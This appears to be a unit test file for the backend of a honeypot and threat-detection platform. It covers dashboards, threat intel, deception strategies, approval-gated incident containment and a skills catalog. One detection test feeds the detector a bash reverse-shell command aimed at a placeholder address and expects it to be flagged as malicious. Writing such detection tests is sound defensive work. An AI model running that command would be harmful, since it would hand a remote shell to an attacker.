import unittest
import sys
from pathlib import Path
from fastapi import HTTPException

backend_dir = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(backend_dir))

from app.database import init_db
from app.seed_data import seed_initial_data
from app.schemas import (
    ContainmentRequest,
    DeceptionAdaptRequest,
    CyberRangeRequest,
    AISkillQueryRequest,
)
from app.routers.detection import PayloadEvaluateRequest

from app.routers.overview import get_overview
from app.routers.events import get_events
from app.routers.threat_intel import get_threat_intel
from app.routers.honeypots import get_honeypots
from app.routers.attackers import get_attackers
from app.routers.detection import get_detection_analytics, evaluate_payload
from app.routers.adaptive_deception import get_deception_state, adapt_strategy
from app.routers.attack_journey import get_attack_journeys
from app.routers.incidents import get_incidents, execute_containment
from app.routers.cyber_range import launch_simulation
from app.routers.skills import list_skills, query_ai_skills
from app.routers.system import get_system_health

class TestSentinelXAPI(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        init_db()
        seed_initial_data()

    def test_01_overview(self):
        data = get_overview()
        self.assertIn("kpis", data)
        self.assertEqual(len(data["kpis"]), 6)
        labels = [k["id"] for k in data["kpis"]]
        self.assertIn("events", labels)
        self.assertIn("honeypots", labels)
        self.assertIn("sessions", labels)
        self.assertIn("incidents", labels)
        self.assertIn("profiles", labels)
        self.assertIn("detection", labels)
        self.assertIn("timeline", data)
        self.assertIn("threatDistribution", data)
        self.assertIn("detectionPerformance", data)
        self.assertIn("systemHealth", data)

    def test_02_events(self):
        data = get_events(limit=5)
        self.assertIn("events", data)
        self.assertIn("total", data)
        self.assertGreaterEqual(len(data["events"]), 1)

    def test_03_threat_intel(self):
        data = get_threat_intel()
        self.assertIn("globalActivity", data)
        self.assertIn("categories", data)
        self.assertIn("topSources", data)
        self.assertIn("enrichmentStatus", data)

    def test_04_honeypots(self):
        data = get_honeypots()
        self.assertIn("honeypots", data)
        self.assertGreaterEqual(len(data["honeypots"]), 4)
        services = [h["service_type"] for h in data["honeypots"]]
        self.assertIn("SSH", services)

    def test_05_attackers(self):
        data = get_attackers()
        self.assertIn("profiles", data)
        self.assertGreaterEqual(len(data["profiles"]), 1)
        for p in data["profiles"]:
            self.assertIn("risk_score", p)
            self.assertIn("ip", p)

    def test_06_detection_analytics(self):
        data = get_detection_analytics()
        self.assertIn("models", data)
        self.assertEqual(len(data["models"]), 4)
        self.assertIn("activeModel", data)
        self.assertIn("comparison", data)

    def test_07_detection_evaluation(self):
        req = PayloadEvaluateRequest(
            payload="bash -i >& /dev/tcp/10.0.0.1/4242 0>&1 /bin/sh curl",
            service="SSH",
            port=22
        )
        res = evaluate_payload(req)
        self.assertIn("anomaly_score", res)
        self.assertTrue(res["is_anomaly"])
        self.assertIn("Malicious", res["classification"])

    def test_08_adaptive_deception_state(self):
        data = get_deception_state()
        self.assertIn("loop_stages", data)
        self.assertEqual(len(data["loop_stages"]), 6)
        self.assertIn("current_strategy", data)
        self.assertIn("selected_decoy", data)

    def test_09_adaptive_deception_adaptation(self):
        admin_user = {"username": "admin", "role": "admin", "full_name": "SecOps Director"}
        req = DeceptionAdaptRequest(strategy="tarpit_delay", target_ip="198.51.100.99")
        res = adapt_strategy(req, current_user=admin_user)
        self.assertTrue(res["success"])
        self.assertEqual(res["details"]["new_strategy"], "tarpit_delay")

    def test_10_attack_journey(self):
        data = get_attack_journeys()
        self.assertIn("journeys", data)
        self.assertGreaterEqual(len(data["journeys"]), 1)
        j = data["journeys"][0]
        self.assertIn("steps", j)
        self.assertGreaterEqual(len(j["steps"]), 1)
        self.assertIn("technique_id", j["steps"][0])

    def test_11_incidents(self):
        data = get_incidents()
        self.assertIn("incidents", data)
        self.assertGreaterEqual(len(data["incidents"]), 1)

    def test_12_incident_containment_forbidden_without_admin_approval(self):
        admin_user = {"username": "admin", "role": "admin", "full_name": "SecOps Director"}
        req = ContainmentRequest(action="isolate_ip", admin_approved=False)
        with self.assertRaises(HTTPException) as ctx:
            execute_containment("inc-2026-001", req, current_user=admin_user)
        self.assertEqual(ctx.exception.status_code, 403)

    def test_13_incident_containment_authorized(self):
        admin_user = {"username": "admin", "role": "admin", "full_name": "SecOps Director"}
        req = ContainmentRequest(action="isolate_ip", admin_approved=True)
        res = execute_containment("inc-2026-001", req, current_user=admin_user)
        self.assertTrue(res["success"])
        self.assertEqual(res["status"], "contained")

    def test_14_cyber_range_simulation(self):
        admin_user = {"username": "admin", "role": "admin", "full_name": "SecOps Director"}
        req = CyberRangeRequest(scenario_id="ssh_bruteforce")
        res = launch_simulation(req, current_user=admin_user)
        self.assertTrue(res["success"])
        self.assertIn("events_generated", res)
        self.assertGreaterEqual(res["events_generated"], 1)

    def test_15_skills_catalog(self):
        data = list_skills()
        self.assertIn("skills", data)
        self.assertGreaterEqual(len(data["skills"]), 17)

    def test_16_skills_ai_access_query(self):
        req = AISkillQueryRequest(task_query="implement adaptive tarpit in FastAPI")
        res = query_ai_skills(req)
        self.assertIn("recommended_skills", res)
        self.assertGreaterEqual(len(res["recommended_skills"]), 1)
        skill_ids = [s["id"] for s in res["recommended_skills"]]
        self.assertTrue(any("adaptive-deception" in s or "fastapi" in s for s in skill_ids))

    def test_17_system_health(self):
        data = get_system_health()
        self.assertEqual(data["db_status"], "connected")
        self.assertIn("cpu_percent", data)
        self.assertIn("memory_percent", data)

if __name__ == "__main__":
    unittest.main()
